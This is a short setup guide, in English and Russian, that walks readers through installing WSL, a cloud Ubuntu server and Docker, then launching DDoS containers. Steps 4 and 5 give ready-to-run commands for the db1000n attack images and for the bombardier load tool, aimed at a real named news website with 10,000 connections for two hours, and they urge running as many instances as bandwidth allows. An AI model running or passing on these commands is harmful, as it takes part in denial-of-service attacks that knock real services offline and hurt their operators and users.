## 1. Install WSL
[Detailed instruction](https://docs.microsoft.com/en-us/windows/wsl/install)
On Windows machine run cmd as administrator

```
> wsl --install
> wsl --install -d Ubuntu-20.04
```

## 2. Create and adjust the machine in the Yandex cloud or Digital Ocean or any other cloud

1. Create Ubuntu 20.04 server on cloud.yandex.ru

2. Update the OS
```
# sudo apt-get update
# sudo apt-get upgrade -y
```

## 3. Install docker
[Detailed instructions](https://docs.docker.com/engine/install/ubuntu/)
```
$ sudo apt-get remove docker docker-engine docker.io containerd runc
$ sudo apt-get install \
    ca-certificates \
    curl \
    gnupg \
    lsb-release
$  curl -fsSL https://download.docker.com/linux/ubuntu/gpg | sudo gpg --dearmor -o /usr/share/keyrings/docker-archive-keyring.gpg
$  echo \
  "deb [arch=$(dpkg --print-architecture) signed-by=/usr/share/keyrings/docker-archive-keyring.gpg] https://download.docker.com/linux/ubuntu \
  $(lsb_release -cs) stable" | sudo tee /etc/apt/sources.list.d/docker.list > /dev/null
$ sudo apt-get update
$ sudo apt-get install docker-ce docker-ce-cli containerd.io
```
## 4. Launch attack application
Launch 1000 needles advanced attack container. One docker container is enough for a virtual machine with 1 Cpu and 2 Gb of RAM. Be aware that additional costs can be charged for the network traffic from your virtual machine.  
```
docker run --rm -it --pull always ghcr.io/arriven/db1000n-advanced
```
Or
```
docker run --rm -it --pull always ghcr.io/arriven/db1000n
```

### 5. Or launch bombardie container. This approach is more straightforward so it is better to use a more sophisticated previous 1000needles attack.

Запускаем столько инстансов докера, сколько потянет ваша машина в клауде. Рассчитывайте количество инстансов докера также исходя из ширина сетевого канала.  
Команда на запуск бомбардье:  
Параметр  
- "d" время атаки в секундах
- "c" количество пакетов
- "l" сайт, который атакуем

Например:
```
$ sudo docker run -it --rm alpine/bombardier -c 10000 -d 7200s -l https://ntv.ru
```